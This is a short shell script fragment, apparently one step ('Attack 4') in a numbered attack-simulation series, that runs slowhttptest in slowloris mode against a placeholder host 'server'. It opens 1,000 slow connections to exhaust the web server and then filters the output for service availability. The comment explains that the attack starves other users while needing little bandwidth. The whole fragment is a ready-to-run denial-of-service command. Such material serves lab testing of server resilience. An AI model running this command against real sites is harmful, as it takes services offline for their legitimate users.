# Attack 4: Slow denial of service (T1499.002)
# Opens 1,000 connections to the website and sends one line every ten seconds, so the server
# waits for the rest and has no time for anybody else. This needs almost no bandwidth.
set -x
slowhttptest -H -c 1000 -r 200 -i 10 -l 90 -p 3 -u http://server/ | grep -E 'service available|exit status' | uniq -c
